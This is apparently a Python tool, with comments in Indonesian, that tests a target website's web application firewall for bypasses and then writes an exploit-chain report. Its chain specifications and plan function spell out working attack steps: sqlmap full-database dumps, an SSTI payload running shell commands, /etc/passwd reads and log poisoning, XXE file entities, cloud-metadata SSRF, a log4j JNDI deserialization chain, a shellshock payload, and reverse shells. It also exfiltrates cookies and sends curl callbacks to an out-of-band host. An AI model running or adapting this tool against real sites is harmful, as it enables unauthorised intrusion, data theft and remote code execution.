"""waf_chain: WAF bypass -> rencana rantai exploit, otomatis.

Alur:
  1. klasifikasi WAF (cf-edge / origin)
  2. kirim signature yang sama di banyak penempatan (query/header/cookie/path/body)
  3. kalau ada penempatan yang DIBLOKIR dan penempatan body yang LOLOS,
     itu bypass -> susun rencana rantai (JNDI/log4j, CGI/shellshock, dsb)
  4. tulis laporan markdown + JSON

    python menvora_tools.py waf_chain https://target

Dipulihkan dari Decepticon MCP lama: nama tool `waf_*` + workflow WAF-<host>.json.
"""
from __future__ import annotations

import json
import time
import uuid
from pathlib import Path

import waf_body_bypass as B
import waf

REPORTS = Path(__file__).parent.parent / "reports"
PLACEMENTS = ("query", "header", "cookie", "path", "body-form", "body-json",
              "body-text", "body-xml", "body-chunked")
BODY = {"body-form", "body-json", "body-text", "body-xml", "body-chunked"}


def matrix(url: str, delay: float = 0.8, sigs: list[str] | None = None) -> list[dict]:
    nonce = uuid.uuid4().hex[:8]
    rows = []
    wanted = {k: v for k, v in B.SIGS.items() if not sigs or k in sigs or k.split("-")[0] in sigs}
    for sig_name, sig in wanted.items():
        for kind in PLACEMENTS:
            resp = B.fetch(f"{url.rstrip('/')}/waf-lab-{nonce}", kind, sig)
            rows.append({"sig": sig_name, "placement": kind, "status": resp["status"],
                         "state": B.state(resp), "len": resp["len"]})
            time.sleep(delay)
    return rows


def analyse(rows: list[dict]) -> dict:
    out = {}
    for sig in {r["sig"] for r in rows}:
        block = {r["placement"] for r in rows if r["sig"] == sig and r["state"] == "blocked"}
        passed = {r["placement"] for r in rows if r["sig"] == sig and r["state"] == "passed"}
        bypass = sorted(passed & BODY) if block else []
        out[sig] = {"blocked": sorted(block), "passed": sorted(passed), "bypass_body": bypass}
    return out


# Rencana terstruktur: tiap langkah punya tool, verifikasi, dan level bukti yang
# ditargetkan. Ini yang bisa dijadikan auto exploit chain.
CHAIN_SPECS = {
    "sqli": {"class": "sqli", "target_level": 3, "steps": [
        {"tool": "sqlmap", "args": "-u {url} --batch --level=5 --risk=3 --technique=BEUST --dbs",
         "verify": "daftar database muncul"},
        {"tool": "sqlmap", "args": "-u {url} --batch --dbs --dump-all --exclude-sysdbs",
         "verify": "ROWS=n dengan data nyata"},
        {"tool": "manual_request", "args": "GET /admin dengan cookie hasil dump", "verify": "akses admin"}]},
    "xss": {"class": "xss", "target_level": 2, "steps": [
        {"tool": "manual_request", "args": "kirim payload di body yang lolos", "verify": "payload muncul tanpa encoding di respons"},
        {"tool": "browser", "args": "buka halaman, cek eksekusi", "verify": "dialog/console jalan"},
        {"tool": "oob_token", "args": "exfil document.cookie ke callback", "verify": "cookie admin diterima"}]},
    "ssti": {"class": "ssti", "target_level": 4, "steps": [
        {"tool": "manual_request", "args": "{{7*7}} -> cek 49", "verify": "evaluasi template"},
        {"tool": "manual_request", "args": "{{cycler.__init__.__globals__.os.popen('id').read()}}", "verify": "uid= keluar"},
        {"tool": "listener", "args": "reverse shell dari template", "verify": "shell"}]},
    "lfi": {"class": "lfi", "target_level": 4, "steps": [
        {"tool": "manual_request", "args": "../../../../../../etc/passwd", "verify": "root:x:0:0"},
        {"tool": "manual_request", "args": "php://filter/convert.base64-encode/resource=index.php", "verify": "source terbaca"},
        {"tool": "manual_shell", "args": "log poison -> include log", "verify": "RCE"},
        {"tool": "php_filter_chain", "args": "filter chain generator -> RCE", "verify": "shell"}]},
    "xxe": {"class": "xxe", "target_level": 3, "steps": [
        {"tool": "oob_token", "args": "entity SYSTEM http://oob/<token>", "verify": "callback diterima"},
        {"tool": "manual_request", "args": "entity file:///etc/passwd", "verify": "isi file di respons"},
        {"tool": "manual_request", "args": "expect://id (kalau expect aktif)", "verify": "RCE"}]},
    "cmdi": {"class": "rce", "target_level": 4, "steps": [
        {"tool": "oob_token", "args": "curl http://oob/<token>", "verify": "callback"},
        {"tool": "manual_request", "args": "; id", "verify": "uid= di respons"},
        {"tool": "manual_listener", "args": "tangkap reverse shell", "verify": "shell"}]},
    "ssrf": {"class": "ssrf", "target_level": 3, "steps": [
        {"tool": "oob_token", "args": "url=http://oob/<token>", "verify": "callback"},
        {"tool": "manual_request", "args": "http://169.254.169.254/latest/meta-data/", "verify": "metadata"},
        {"tool": "manual_request", "args": "gopher://127.0.0.1:6379 redis", "verify": "baca/tulis internal"}]},
    "log4j": {"class": "rce", "target_level": 4, "steps": [
        {"tool": "ldap_responder", "args": "javaSerializedData gadget", "verify": "deserialisasi"},
        {"tool": "manual_listener", "args": "reverse shell dari JNDI", "verify": "shell"}]},
    "shellshock": {"class": "rce", "target_level": 4, "steps": [
        {"tool": "manual_request", "args": "() { :; }; /bin/bash -c 'id'", "verify": "uid= di respons"}]},
}


def chain_spec(sig: str) -> dict | None:
    base = sig.split("-")[0]
    spec = CHAIN_SPECS.get(base)
    return {**spec, "trigger": sig} if spec else None


def plan(sig: str) -> list[str]:
    if sig == "log4j":
        return [
            "Payload JNDI dikirim di body (lolos WAF).",
            "Jalankan LDAP responder (labs/log4j-rce-origin/ldap_server.py) yang mengirim javaSerializedData.",
            "Generate gadget: java Gen \"touch /proof/RCE\" (CommonsCollections6).",
            "Origin deserialisasi -> Runtime.exec -> bukti file/DB/shell.",
            "Kalau origin memakai JDK baru, cek trustSerialData / trustURLCodebase.",
        ]
    spec = chain_spec(sig)
    if spec:
        return [f"{st['tool']}: {st['args']}  (verifikasi: {st['verify']})" for st in spec["steps"]]
    if sig == "shellshock":
        return [
            "Payload shellshock dikirim di body (lolos WAF).",
            "Cari origin CGI/bash yang membaca body sebagai env (CGI, mod_cgi, FastCGI).",
            "Uji dengan `() { :; }; /bin/bash -c 'id > /tmp/p'`.",
        ]
    return ["Tidak ada bypass pada matrix ini."]


def run(url: str, delay: float = 0.8, sigs: list[str] | None = None) -> dict:
    info = waf.classify(url)
    rows = matrix(url, delay, sigs)
    ana = analyse(rows)
    bypass = {s: v for s, v in ana.items() if v["bypass_body"]}
    REPORTS.mkdir(parents=True, exist_ok=True)
    ts = time.strftime("%Y%m%d-%H%M%S", time.gmtime())
    host = url.split("//")[-1].split("/")[0].replace(":", "-")
    report = {
        "url": url, "generated": ts, "waf": info, "matrix": rows,
        "analysis": ana, "bypass": {s: v["bypass_body"] for s, v in bypass.items()},
        "chains": [c for c in (chain_spec(s) for s in bypass) if c],
        "verdict": "bypass" if bypass else ("inconclusive: tidak ada penempatan yang diblokir" if not any(a["blocked"] for a in ana.values()) else "no bypass"),
    }
    (REPORTS / f"waf-chain-{host}-{ts}.json").write_text(json.dumps(report, indent=1))
    lines = [f"# WAF chain report {url}", "", f"- WAF: {info.get('class')} ({info.get('server')})",
             f"- Verdict: **{report['verdict']}**", "", "| Signature | Diblokir di | Lolos di body |", "|---|---|---|"]
    for s, v in ana.items():
        lines.append(f"| {s} | {', '.join(v['blocked']) or '-'} | {', '.join(v['bypass_body']) or '-'} |")
    for s in bypass:
        lines += ["", f"## Rencana rantai: {s}", "", *[f"{n}. {step}" for n, step in enumerate(plan(s), 1)]]
        spec = chain_spec(s)
        if spec:
            lines += ["", f"Target level bukti: L{spec['target_level']}"]
    (REPORTS / f"waf-chain-{host}-{ts}.md").write_text("\n".join(lines) + "\n")
    return report


if __name__ == "__main__":
    import sys
    if len(sys.argv) == 1:
        # self-check of the detection logic (no network)
        rows = [
            {"sig": "log4j", "placement": "header", "state": "blocked"},
            {"sig": "log4j", "placement": "body-json", "state": "passed"},
            {"sig": "shellshock", "placement": "query", "state": "passed"},
        ]
        res = analyse(rows)
        assert res["log4j"]["bypass_body"] == ["body-json"], res
        assert res["shellshock"]["bypass_body"] == [], res
        print("selftest ok")
    else:
        url = sys.argv[1]
        sigs = [x for x in sys.argv[2].split(",")] if len(sys.argv) > 2 else None
        rep = run(url, sigs=sigs)
        print(json.dumps({"waf": rep["waf"].get("class"), "verdict": rep["verdict"],
                          "bypass": rep["bypass"], "chains": [c["class"] for c in rep["chains"]]}, indent=1))
